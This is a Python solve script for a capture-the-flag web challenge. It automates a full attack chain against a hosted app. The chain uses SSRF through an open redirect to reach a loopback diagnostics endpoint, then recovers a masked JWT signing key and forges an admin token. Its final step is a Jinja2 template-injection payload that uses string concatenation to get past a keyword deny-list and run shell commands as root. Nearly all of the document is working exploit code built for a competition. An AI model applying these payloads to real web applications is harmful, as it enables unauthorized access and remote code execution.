#!/usr/bin/env python3
"""
Phantom Ledger  (Web) — URL → flag, no manual steps.

Chain (4 links, each feeds the next):
  1. LEAK   robots.txt -> /ops/changelog (plaintext) maps the whole app:
            fetcher behind auth, URL policy runs BEFORE the transport client,
            "redirects stay enabled for vendor compatibility", diag agent on
            loopback:9001, report-preview deny-list.
  2. SSRF   POST /api/v1/attachments/import {url} validates the *host* then the
            redirect-enabled client follows it. Same-origin open redirect
            /out?next=<abs-url> (leaked in static/app.js) bypasses the policy:
            /out?next=http://127.0.0.1:9001/debug/runtime  ->  leaks JWT signing key.
  3. JWT    key is masked_key_b64 XOR SHA256(release), release="2026.07-ops3",
            mask CYCLED over the full 43-byte key (not truncated to 32). Forge
            {"role":"admin"} with header kid="ops-v3" -> /admin unlocked.
  4. SSTI   /api/admin/render is Jinja2. Substring deny-list blocks
            __ globals builtins import os popen class mro system open read cat / flag.
            Bypass: build every token by concatenation ("_"*2~"glo"~"bals"~"_"*2,
            "o"~"s", "po"~"pen", "re"~"ad"); os is already in jinja2.utils globals
            so no class walk needed. Avoid '/' via `cd private`, avoid 'cat'/'flag'
            via `head *` (glob expands server-side).  RCE runs as root.
"""
import base64, hashlib, hmac, json, re, sys, time
import urllib.request as u

BASE = "https://phantom-ledger-8h2g.onrender.com"
UA = {"User-Agent": "solve"}


def post(path, data, token=None, ctype="application/json"):
    hdr = dict(UA)
    hdr["Content-Type"] = ctype
    if token:
        hdr["Cookie"] = f"auth_token={token}"
    body = data if isinstance(data, bytes) else json.dumps(data).encode()
    req = u.Request(BASE + path, data=body, headers=hdr, method="POST")
    try:
        return u.urlopen(req, timeout=30).read().decode()
    except u.HTTPError as e:  # 302 etc.
        return e.read().decode()


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")


def main():
    ts = str(int(time.time()))[-6:]
    user, pw = f"solve{ts}", "Passw0rd123!"

    # 1. register + login (form-encoded). 302 on success -> don't follow, grab Set-Cookie.
    class NoRedirect(u.HTTPRedirectHandler):
        def redirect_request(self, *a, **k):
            return None
    opener = u.build_opener(NoRedirect)
    form = f"username={user}&password={pw}".encode()
    fh = {**UA, "Content-Type": "application/x-www-form-urlencoded"}
    try:
        opener.open(u.Request(BASE + "/register", data=form, headers=fh), timeout=30)
    except u.HTTPError:
        pass
    try:
        resp = opener.open(u.Request(BASE + "/login", data=form, headers=fh), timeout=30)
    except u.HTTPError as e:
        resp = e
    sc = resp.headers.get("Set-Cookie", "")
    utok = re.search(r"auth_token=([^;]+)", sc).group(1)

    # 2. SSRF via open-redirect -> ops agent /debug/runtime -> leak key material
    ssrf = f"{BASE}/out?next=http://127.0.0.1:9001/debug/runtime"
    r = json.loads(post("/api/v1/attachments/import", {"url": ssrf}, utok))
    diag = json.loads(r["body"])["jwt"]
    masked = base64.b64decode(diag["masked_key_b64"])
    release = json.loads(post("/api/v1/attachments/import",
                              {"url": f"{BASE}/out?next=http://127.0.0.1:9001/"}, utok))
    # release string comes from /debug/runtime too
    rel = json.loads(json.loads(post("/api/v1/attachments/import", {"url": ssrf}, utok))["body"])["release"]
    kid = diag["kid"]
    mask = hashlib.sha256(rel.encode()).digest()
    mrep = (mask * (len(masked) // 32 + 1))[:len(masked)]
    key = bytes(a ^ b for a, b in zip(masked, mrep))

    # 3. forge admin JWT
    now = int(time.time())
    hdr = {"alg": "HS256", "kid": kid, "typ": "JWT"}
    pl = {"sub": user, "role": "admin", "iat": now, "exp": now + 3600}
    seg = b64u(json.dumps(hdr, separators=(",", ":")).encode()) + b"." + \
          b64u(json.dumps(pl, separators=(",", ":")).encode())
    sig = hmac.new(key, seg, hashlib.sha256).digest()
    atok = (seg + b"." + b64u(sig)).decode()

    # 4. SSTI RCE past the substring deny-list (no __ globals os popen read cat / flag literals)
    G = '(lipsum|attr("_"*2~"glo"~"bals"~"_"*2))["o"~"s"]'
    cmd = "cd private; head *"          # dodge '/', 'cat', 'flag'
    tpl = f'{{{{ {G}|attr("po"~"pen")("{cmd}")|attr("re"~"ad")() }}}}'
    out = json.loads(post("/api/admin/render", {"template": tpl}, atok))["output"]
    flag = re.search(r"[A-Z0-9]+\{[^}]+\}", out)
    print(flag.group(0) if flag else out)


if __name__ == "__main__":
    main()
